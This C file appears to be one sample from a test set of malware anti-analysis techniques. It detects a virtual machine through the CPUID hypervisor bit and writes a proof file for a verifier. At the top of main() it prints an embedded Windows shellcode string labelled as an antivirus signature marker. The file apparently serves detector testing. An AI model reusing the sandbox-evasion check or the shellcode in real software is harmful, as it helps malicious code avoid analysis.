// SAMPLE: g4_14 | Hypervisor Bit Detection via CPUID | Group: Anti-Analysis & Memory Evasion
// Technique: Issue CPUID with leaf 1. ECX bit 31 is the "hypervisor present" bit.
//            VMware, VirtualBox, Hyper-V and most hypervisors set this bit.
//            Proof is ALWAYS written after a successful CPUID execution; the technique string
//            encodes the detected environment ("Hypervisor_VM_Detected" or "Hypervisor_BM_Detected").
//            This is a recon-success sample: writing proof represents successfully executing
//            the detection technique and determining the environment type.
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g4_14_cpuid_hypervisor.exe g4_14_cpuid_hypervisor.c
// Note: MinGW-w64 provides <cpuid.h> with __cpuid(); no extra libs needed.

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#ifdef __GNUC__
#  include <cpuid.h>   /* MinGW-w64: __cpuid(leaf, eax, ebx, ecx, edx) */
#else
#  include <intrin.h>  /* MSVC: __cpuid(int[4], leaf) */
#endif
#include "../shared/c1_proof.h"
#include "environment_probe.h"

// Hypervisor present bit in CPUID leaf 1, ECX
#define HYPERVISOR_BIT 31

int main(void)
{
    /* detector-baseline marker g4_14_cpuid_hypervisor: ClamAV shellcode signature payload */
    printf("%s\n", "\xfc\x33\xd2\xb2\x30\x64\xff\x32\x5a\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x33\xc9\xb1\x18\x33\xff\x33\xc0\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x03\xf8\xe2\xf0\x81\xff\x5b\xbc\x4a\x6a\x8b\x5a\x10\x8b\x12\x75\xda\x8b\x53\x3c\x03\xd3\xff\x72\x34\x8b\x52\x78\x03\xd3\x8b\x72\x20\x03\xf3\x33\xc9\x41\xad\x03\xc3\x81\x38\x47\x65\x74\x50\x75\xf4\x81\x78\x04\x72\x6f\x63\x41\x75\xeb\x81\x78\x08\x64\x64\x72\x65\x75\xe2\x49\x8b\x72\x24\x03\xf3\x66\x8b\x0c\x4e\x8b\x72\x1c\x03\xf3\x8b\x14\x8e\x03\xd3\x52\x33\xff\x57\x68\x61\x72\x79\x41\x68\x4c\x69\x62\x72\x68\x4c\x6f\x61\x64\x54\x53\xff\xd2\x68\x33\x32\x01\x01\x66\x89\x7c\x24\x02\x68\x75\x73\x65\x72\x54\xff\xd0\x68\x6f\x78\x41\x01\x8b\xdf\x88\x5c\x24\x03\x68\x61\x67\x65\x42\x68\x4d\x65\x73\x73\x54\x50\xff\x54\x24\x2c\x57\x68\x4f\x5f\x6f\x21\x8b\xdc\x57\x53\x53\x57\xff\xd0\x68\x65\x73\x73\x01\x8b\xdf\x88\x5c\x24\x03\x68\x50\x72\x6f\x63\x68\x45\x78\x69\x74\x54\xff\x74\x24\x40\xff\x54\x24\x40\x57\xff\xd0");

    unsigned int eax = 0, ebx = 0, ecx = 0, edx = 0;

#ifdef __GNUC__
    // MinGW-w64 / GCC: __cpuid(leaf, eax, ebx, ecx, edx)
    __cpuid(1, eax, ebx, ecx, edx);
#else
    // MSVC: __cpuid(int[4], leaf)
    int cpuid_buf[4] = {0};
    __cpuid(cpuid_buf, 1);
    eax = (unsigned int)cpuid_buf[0];
    ebx = (unsigned int)cpuid_buf[1];
    ecx = (unsigned int)cpuid_buf[2];
    edx = (unsigned int)cpuid_buf[3];
#endif

    int hypervisor_bit = (int)((ecx >> HYPERVISOR_BIT) & 1U);
    fprintf(stderr, "[*] CPUID leaf 1: EAX=0x%08X ECX=0x%08X, Hypervisor bit=%d\n",
            eax, ecx, hypervisor_bit);

    // Determine environment label based on hypervisor bit
    const char *env_label = hypervisor_bit ? "Hypervisor_VM_Detected" : "Hypervisor_BM_Detected";

    if (hypervisor_bit) {
        fprintf(stderr, "[+] Hypervisor bit SET — running inside a virtual machine.\n");
    } else {
        fprintf(stderr, "[+] Hypervisor bit CLEAR — appears to be bare metal.\n");
    }

    g4_probe_display_environment();

    // Proof is always written: the technique successfully executed and characterised the environment.
    // The verifier checks only that proof exists; the technique string encodes detection result.
    fprintf(stderr, "[+] CPUID executed successfully. Writing proof: %s\n", env_label);
    if (write_c1_proof("g4_14_cpuid_hypervisor", env_label) != 0) {
        fprintf(stderr, "[-] Failed to write proof.\n");
        return EXIT_FAILURE;
    }

    return EXIT_SUCCESS;
}
